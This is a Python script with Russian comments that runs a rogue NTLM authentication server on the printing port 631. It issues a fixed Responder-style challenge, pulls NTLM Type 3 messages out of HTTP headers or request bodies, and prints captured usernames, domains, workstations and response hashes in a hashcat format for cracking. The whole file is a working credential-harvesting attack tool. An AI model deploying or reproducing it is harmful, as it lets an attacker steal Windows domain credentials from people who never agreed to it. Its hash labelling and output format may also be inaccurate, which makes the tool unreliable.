#!/usr/bin/env python3
import base64
import os
import struct
from http.server import BaseHTTPRequestHandler, HTTPServer
from socketserver import ThreadingMixIn


# -----------------------------------------
# NTLM Type 3 Parser
# -----------------------------------------
def parse_ntlm_type3(msg: bytes):
    """
    Возвращает:
    username, domain, workstation, lm_hash, ntlm_hash
    """

    def read_field(offset):
        length, alloc, offset2 = struct.unpack("<HHI", msg[offset:offset+8])
        return msg[offset2:offset2+length]

    username = read_field(36).decode("utf-16le", errors="ignore")
    domain = read_field(28).decode("utf-16le", errors="ignore")
    workstation = read_field(44).decode("utf-16le", errors="ignore")

    lm_response = read_field(12).hex()
    ntlm_response = read_field(20).hex()

    return username, domain, workstation, lm_response, ntlm_response


# -----------------------------------------
# HTTP Handler
# -----------------------------------------
class NTLMHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"   # важный фикс для NTLM

    # ---- принудительно только POST ----
    def do_POST(self):
        auth_header = self.headers.get("Authorization")

        # =============================
        # Stage 1 — нет авторизации
        # =============================
        if not auth_header:
            self.send_response(401)
            self.send_header("WWW-Authenticate", "NTLM")
            self.end_headers()
            self.close_connection = True
            return

        # =============================
        # NTLM внутри Authorization
        # =============================
        if auth_header.startswith("NTLM "):
            ntlm_msg = base64.b64decode(auth_header[5:])
            msg_type = ntlm_msg[8]

            # --------------------
            # Type 1 → Type 2
            # --------------------
            if msg_type == 1:

                # фиксированный challenge (как в responder)
                challenge = b"\x11\x22\x33\x44\x55\x66\x77\x88"

                flags = b"\x15\x82\x8a\xe2"  # рабочие NTLM флаги

                type2 = (
                    b"NTLMSSP\x00"
                    + b"\x02\x00\x00\x00"
                    + b"\x00" * 8
                    + challenge
                    + flags
                )

                self.send_response(401)
                self.send_header("WWW-Authenticate",
                                 "NTLM " + base64.b64encode(type2).decode())
                self.send_header("Connection", "close")
                self.end_headers()
                self.close_connection = True
                return

            # --------------------
            # Type 3 → Capture
            # --------------------
            elif msg_type == 3:
                username, domain, workstation, lm, ntlm = parse_ntlm_type3(ntlm_msg)

                # ----- формат hashcat -----
                hashcat = (
                    f"{username}::{domain}:{lm}:{ntlm}:1122334455667788"
                )

                print("\n================ NTLMv2 CAPTURED =================")
                print(f"User:        {username}")
                print(f"Domain:      {domain}")
                print(f"Workstation: {workstation}")
                print(f"LM:          {lm}")
                print(f"NTLM:        {ntlm}")
                print("-------------------------------------------------")
                print("HASHCAT FORMAT:")
                print(hashcat)
                print("=================================================\n")

                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(b"OK\n")
                self.close_connection = True
                return

        # =============================
        # NTLM в теле запроса (PRINT / IPP / WebDAV)
        # =============================
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length)

        if b"NTLMSSP" in body:
            ntlm_offset = body.index(b"NTLMSSP")
            ntlm_msg = body[ntlm_offset:]
            try:
                msg_type = ntlm_msg[8]
            except:
                msg_type = None

            if msg_type == 3:
                username, domain, workstation, lm, ntlm = parse_ntlm_type3(ntlm_msg)

                hashcat = (
                    f"{username}::{domain}:{lm}:{ntlm}:1122334455667788"
                )

                print("\n================ NTLMv2 BODY CAPTURED =============")
                print(f"User:        {username}")
                print(f"Domain:      {domain}")
                print(f"Workstation: {workstation}")
                print(f"LM:          {lm}")
                print(f"NTLM:        {ntlm}")
                print("-------------------------------------------------")
                print("HASHCAT FORMAT:")
                print(hashcat)
                print("=================================================\n")

        # финальный ответ
        self.send_response(401)
        self.send_header("WWW-Authenticate", "NTLM")
        self.send_header("Connection", "close")
        self.end_headers()
        self.close_connection = True


# -----------------------------------------
# Threaded HTTP server
# -----------------------------------------
class ThreadedHTTPServer(ThreadingMixIn, HTTPServer):
    daemon_threads = True


# -----------------------------------------
# RUN
# -----------------------------------------
if __name__ == "__main__":
    server = ThreadedHTTPServer(("", 631), NTLMHandler)
    print("[*] NTLM capture POST server listening on 0.0.0.0:631")
    print("[*] Waiting for NTLM authentication...")
    server.serve_forever()
